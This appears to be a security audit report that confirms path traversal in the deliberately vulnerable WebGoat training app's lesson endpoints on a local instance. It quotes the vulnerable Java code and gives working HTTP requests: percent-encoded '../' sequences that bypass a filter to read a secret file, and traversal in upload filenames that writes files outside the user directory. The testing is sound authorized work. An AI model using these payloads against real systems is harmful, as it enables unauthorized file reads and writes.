# H5 Audit — Path traversal in WebGoat `lessons/pathtraversal`

**Hypothesis:** Path traversal lesson upload/retrieval endpoints accept filename or path parameters and do not fully constrain file access to the intended directory.

**Class:** `path-traversal`  
**Location:** `lessons/pathtraversal`  
**Auditor method:** Independent source review under `targets/webgoat/` + live manual HTTP against `http://localhost:8280/WebGoat`. No verifier evidence consulted. No WebGoat hint/solution panels used.

**Verdict:** `audited-confirmed`

---

## Source (independent)

### A. Upload — `fullName` / original filename joined into `new File(dir, name)`

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java`

```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```

`uploadDirectory` is `webGoatHomeDirectory/PathTraversal/<username>`. There is no normalization or basenaming of `fullName` before the join. Path segments such as `../` therefore resolve outside the per-user directory.

Callers:

| Endpoint | Parameter used as path segment |
|---|---|
| `POST /PathTraversal/profile-upload` | request param `fullName` |
| `POST /PathTraversal/profile-upload-remove-user-input` | `file.getOriginalFilename()` |

Success detection (server-side) compares canonical parent of the written file to the expected upload directory — i.e. the lesson itself treats parent-directory escape as the exploit condition:

```java
return !expectedUploadDirectory.getCanonicalPath()
    .equals(uploadedFile.getParentFile().getCanonicalPath());
```

### B. Retrieval — `id` joined into `new File(catsDir, id + ".jpg")` with incomplete filter

`targets/webgoat/src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java`

```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```

The filter inspects the *raw* query string for literal `..` or `/`. Percent-encoded forms (`%2e%2e`, `%2f`) do not match that check; `getParameter("id")` still decodes them. Intended directory is `.../PathTraversal/cats/`; a secret file is written two levels up at `.../path-traversal-secret.jpg`.

---

## Live reproduction

**Auth:** Registered user `auditpt71442` via `POST /WebGoat/register.mvc`. Session cookie `JSESSIONID` used for all requests below.

### 1. Retrieval path traversal (independent payload + marker)

**Success criterion:** Content of a file outside `.../PathTraversal/cats/` is returned when only the `id` parameter is attacker-controlled.

**Control — in-directory image:**

```http
GET /WebGoat/PathTraversal/random-picture?id=1
```

Observed: HTTP 200, body is base64-encoded JPEG (starts `/9j/4AAQ...`).

**Blocked — literal traversal:**

```http
GET /WebGoat/PathTraversal/random-picture?id=../path-traversal-secret
```

Observed: HTTP 400, body `Illegal characters are not allowed in the query params`.

**Independent bypass — fully percent-encoded traversal:**

```http
GET /WebGoat/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret
```

(`id` decodes to `../../path-traversal-secret`; code appends `.jpg` → file outside cats dir.)

**Observed (200):**

- `Content-Type: image/jpeg`
- `Content-Length: 63`
- Body (raw text, not a JPEG):

```
You found it submit the SHA-512 hash of your username as answer
```

**Criterion met:** Encoded `../` sequences bypass the query-string filter; the server reads and returns a file outside the intended cats directory. Reproduced a second time at end of session with the same response body.

### 2. Upload path traversal via `fullName`

**Success criterion:** File written under a directory that is not the per-user `PathTraversal/<username>` folder.

**Control:**

```http
POST /WebGoat/PathTraversal/profile-upload
Content-Type: multipart/form-data

uploadedFile=<tiny jpeg bytes>
fullName=normal.jpg
```

Observed (200): `lessonCompleted: false`, feedback path  
`/home/webgoat/.webgoat-2025.3/PathTraversal/auditpt71442/normal.jpg` — stays in user dir.

**Independent payload:**

```http
POST /WebGoat/PathTraversal/profile-upload
Content-Type: multipart/form-data

uploadedFile=<tiny jpeg bytes>
fullName=../audit-h5-escaped.jpg
```

Observed (200):

```json
{
  "lessonCompleted": true,
  "feedback": "Congratulations. You have successfully completed the assignment.",
  "assignment": "ProfileUpload",
  "attemptWasMade": true
}
```

**Deeper escape (proves unconstrained write, not only one level):**

```http
fullName=../../audit-h5-root.jpg
```

Observed (200): `attemptWasMade: true`, feedback reports write at  
`/home/webgoat/.webgoat-2025.3/audit-h5-root.jpg` — outside `PathTraversal/` entirely.

### 3. Upload path traversal via original filename

```http
POST /WebGoat/PathTraversal/profile-upload-remove-user-input
Content-Type: multipart/form-data

uploadedFileRemoveUserInput=@probe.jpg; filename="../evil-from-filename.jpg"
```

Observed (200): `lessonCompleted: true`, `assignment: ProfileUploadRemoveUserInput`, `attemptWasMade: true`.

---

## Conclusion

Independently reproduced path traversal on both sides of the lesson:

1. **Write:** `fullName` and multipart original filename are joined into filesystem paths without basenaming; `../` writes files outside the intended per-user directory (confirmed by server canonical-path check and assignment success).
2. **Read:** `id` on `/PathTraversal/random-picture` is joined into a path under `cats/`; a raw-query check for `..`/`/` is bypassed with percent-encoding, returning content of a file outside that directory (`path-traversal-secret.jpg` two levels above cats).

Hypothesis **confirmed** under independent retest.
